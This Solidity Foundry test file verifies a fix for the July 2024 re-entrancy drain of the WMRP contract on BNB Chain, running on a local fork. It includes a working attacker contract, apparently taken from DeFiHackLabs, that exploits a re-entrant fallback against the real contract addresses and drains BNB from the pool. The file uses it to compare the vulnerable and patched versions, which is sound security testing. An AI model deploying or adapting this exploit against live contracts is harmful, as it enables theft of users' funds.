// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the MRP / WMRP (Jul 2024) re-entrancy drain.
//
// The fix (patch/fix.diff): WMRP._removeLiquidity() hands the LP's WMRP share out
// (_transfer + _withdraw) BEFORE it sends the BNB share with a raw call, instead of
// after. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/WMRP.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-07-MRP_exp --match-path test/MRP_patch.sol -vv

interface IToken {
    function transfer(address to, uint256 value) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
}

interface IWMRP is IToken {
    function getReserves() external view returns (uint256 ethAmount, uint256 tokenAmount);
    function LPBalanceOf(address account) external view returns (uint256);
    function LPTotalSupply() external view returns (uint256);
    function ETHLPReward() external view returns (uint256);
}

IWMRP constant WMRP = IWMRP(0x35F5cEf517317694DF8c50C894080caA8c92AF7D);
IToken constant MRP = IToken(0xA0Ba9d82014B33137B195b5753F3BC8Bf15700a3);

/// The DeFiHackLabs attack from test/MRP_exp.sol (run inline there by the test
/// contract), moved into its own contract so it can run against both versions.
contract MRPAttacker {
    function attack() external {
        (bool s1,) = address(WMRP).call{value: 43.14 ether}("");
        require(s1, "buy failed");
        WMRP.transfer(address(WMRP), 0);
        MRP.transfer(address(WMRP), MRP.balanceOf(address(this)));
        (bool s2,) = address(WMRP).call{value: 58 ether}("");
        require(s2, "addLiquidity failed");
        WMRP.transfer(address(this), 0);
        MRP.transfer(address(WMRP), 1268 ether);
        WMRP.transfer(address(WMRP), 0);
        require(MRP.balanceOf(address(this)) >= 6000 ether, "The attack is invalid.");
        uint256 transferAmount = MRP.balanceOf(address(this)) / 20;
        for (uint256 i = 0; i < 20; i++) {
            MRP.transfer(address(MRP), transferAmount);
        }
    }

    fallback() external payable {
        if (msg.value > 50 ether && msg.value < 100 ether) {
            address(WMRP).call{value: 58 ether}("");
        }
    }

    function on314Swaper() public pure returns (bytes4) {
        bytes4 selector = bytes4(msg.data);
        if (selector == 0x1457b0ed) {
            return 0x00000000;
        }
        revert("no such function");
    }
}

contract MRPPatchTest is Test {
    uint256 constant SEED = 200 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x35f5cef517317694df8c50c894080caa8c92af7d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 40_122_169);
        vm.label(address(WMRP), "WMRP");
        vm.label(address(MRP), "MRP");
    }

    function _applyPatch() internal {
        vm.etch(address(WMRP), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (MRPAttacker attacker) {
        attacker = new MRPAttacker();
        vm.deal(address(attacker), SEED);
    }

    /// Attack, logging the attacker's BNB and the WMRP pool's tradeable BNB reserve.
    function _attack(string memory tag) internal returns (MRPAttacker attacker, uint256 reserveBefore) {
        attacker = _newAttacker();
        (reserveBefore,) = WMRP.getReserves();
        attacker.attack();
        (uint256 reserveAfter,) = WMRP.getReserves();
        emit log_named_decimal_uint(string.concat(tag, ": attacker BNB (seed 200)"), address(attacker).balance, 18);
        emit log_named_decimal_uint(string.concat(tag, ": WMRP BNB reserve before"), reserveBefore, 18);
        emit log_named_decimal_uint(string.concat(tag, ": WMRP BNB reserve after"), reserveAfter, 18);
    }

    /// Control: on the original WMRP the same attack nets ~17.96 BNB.
    function test_vulnerable_exploitDrainsPool() public {
        (MRPAttacker attacker,) = _attack("vulnerable");
        assertGt(address(attacker).balance, SEED + 17 ether, "vulnerable WMRP should be drained");
    }

    /// Patched WMRP: the identical attack (re-entrant 58 BNB buy included) runs to the end
    /// but loses money, and the pool's BNB reserve is not drained.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (MRPAttacker attacker, uint256 reserveBefore) = _attack("patched");
        (uint256 reserveAfter,) = WMRP.getReserves();
        assertLt(address(attacker).balance, SEED, "attacker must not profit");
        assertGe(reserveAfter, reserveBefore, "pool BNB reserve must not be drained");
    }

    /// Patched WMRP: an honest LP can still add liquidity and remove it, getting its fair
    /// share of BNB and MRP back (the BNB now arrives last).
    function test_patched_addAndRemoveLiquidityStillWork() public {
        _applyPatch();
        LiquidityUser lp = new LiquidityUser();
        vm.deal(address(lp), 20 ether);
        (uint256 ethDeposited, uint256 mrpDeposited, uint256 liquidity) = lp.add(10 ether, 5 ether);
        assertGt(liquidity, 0, "LP minted");
        assertEq(WMRP.LPBalanceOf(address(lp)), liquidity);

        (uint256 ethReserve0, uint256 tokenReserve0) = WMRP.getReserves();
        uint256 lpSupply0 = WMRP.LPTotalSupply();
        uint256 expectedEth = liquidity * ethReserve0 / lpSupply0;
        uint256 expectedMrp = liquidity * tokenReserve0 / lpSupply0;

        (uint256 ethBack, uint256 mrpBack) = lp.remove();
        emit log_named_decimal_uint("LP deposited BNB", ethDeposited, 18);
        emit log_named_decimal_uint("LP got back BNB", ethBack, 18);
        emit log_named_decimal_uint("LP deposited WMRP", mrpDeposited, 18);
        emit log_named_decimal_uint("LP got back MRP", mrpBack, 18);
        assertEq(WMRP.LPBalanceOf(address(lp)), 0, "LP burned");
        assertEq(ethBack, expectedEth, "pro-rata BNB paid");
        assertEq(mrpBack, expectedMrp, "pro-rata MRP paid");
        assertApproxEqRel(ethBack, ethDeposited, 0.001e18, "BNB round trip");
        assertApproxEqRel(mrpBack, mrpDeposited, 0.001e18, "MRP round trip");
    }
}

/// An honest liquidity provider (a contract, like the attacker, so WMRP's EOA-only
/// dividend hook stays out of the way): buy MRP, wrap it, add liquidity, remove it.
contract LiquidityUser {
    function add(uint256 buyBnb, uint256 lpBnb) external returns (uint256 ethIn, uint256 mrpIn, uint256 liquidity) {
        (bool ok,) = address(WMRP).call{value: buyBnb}(""); // buy MRP
        require(ok, "buy");
        WMRP.transfer(address(WMRP), 0); // open the add-liquidity trigger
        MRP.transfer(address(WMRP), MRP.balanceOf(address(this))); // wrap into WMRP (no auto-sell)
        uint256 wmrpBefore = WMRP.balanceOf(address(this));
        uint256 bnbBefore = address(this).balance;
        (ok,) = address(WMRP).call{value: lpBnb}(""); // add liquidity
        require(ok, "addLiquidity");
        ethIn = bnbBefore - address(this).balance;
        // WMRP not taken by addLiquidity is unwrapped back to MRP (this contract held no MRP before)
        mrpIn = wmrpBefore - WMRP.balanceOf(address(this)) - MRP.balanceOf(address(this));
        liquidity = WMRP.LPBalanceOf(address(this));
    }

    function remove() external returns (uint256 ethBack, uint256 mrpBack) {
        uint256 bnbBefore = address(this).balance;
        uint256 mrpBefore = MRP.balanceOf(address(this));
        WMRP.transfer(address(this), 0); // remove liquidity
        ethBack = address(this).balance - bnbBefore;
        mrpBack = MRP.balanceOf(address(this)) - mrpBefore;
    }

    receive() external payable {}

    function on314Swaper() public pure returns (bytes4) {
        return 0x00000000;
    }
}
